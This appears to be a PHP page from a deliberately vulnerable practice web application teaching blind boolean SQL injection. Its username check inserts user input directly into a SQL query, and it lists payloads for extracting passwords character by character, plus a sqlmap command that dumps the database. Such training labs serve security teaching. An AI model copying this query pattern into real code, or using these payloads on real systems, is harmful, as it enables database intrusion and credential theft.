<?php
session_start();
if (!isset($_SESSION['user_id'])) { header('Location: /vulnapp/login.php'); exit; }
require_once '../includes/db.php';
$page_title = 'SQL Injection Blind';
include '../includes/header.php';
$msg=''; $query='';
if(isset($_GET['user'])){
    $user=$_GET['user'];
    $query="SELECT id FROM users WHERE username='$user'";
    $res=mysqli_query($conn,$query);
    $msg = ($res && mysqli_num_rows($res)>0) ? "✅ User exists!" : "❌ User not found.";
    siem_log($conn,'WARN','SQLI_BLIND',"Blind SQLi: user=$user",$query);
}
?>
<div class="container">
<div class="page-title">💉 SQL Injection — Blind Boolean</div>
<div class="page-desc">ID: sqli-03 | CRITICAL — No data shown, only true/false response</div>
<div class="grid-2">
<div class="card">
  <div class="card-title">🔍 User Existence Check</div>
  <form method="GET">
    <div class="form-group"><label>Username</label><input type="text" name="user" value="<?php echo htmlspecialchars($_GET['user']??'admin'); ?>"></div>
    <button type="submit" class="btn btn-danger">Check</button>
  </form>
  <?php if($msg): ?><div class="alert <?php echo strpos($msg,'exists')!==false?'alert-success':'alert-danger'; ?>" style="margin-top:10px;font-size:14px;"><?php echo $msg; ?></div><?php endif; ?>
  <?php if($query): ?><div class="terminal" style="margin-top:8px;"><span style="color:#f85149;">SQL:</span> <?php echo htmlspecialchars($query); ?></div><?php endif; ?>
</div>
<div class="card">
  <div class="card-title">💡 Blind SQLi Payloads</div>
  <div class="hint-box hint-danger"><div class="hint-title">⚡ Boolean Payloads</div>
  True: <code>admin' AND 1=1-- -</code> → User exists<br>
  False: <code>admin' AND 1=2-- -</code> → Not found<br>
  Extract char: <code>admin' AND SUBSTRING(password,1,1)='a'-- -</code><br>
  Length: <code>admin' AND LENGTH(password)=8-- -</code>
  </div>
  <div class="hint-box hint-tip" style="margin-top:8px;"><div class="hint-title">sqlmap Blind</div>
  <code>sqlmap -u "http://localhost/vulnapp/labs/sqli_blind.php?user=admin" --technique=B --dump --batch</code>
  </div>
</div>
</div>
</div>
<?php include '../includes/footer.php'; ?>
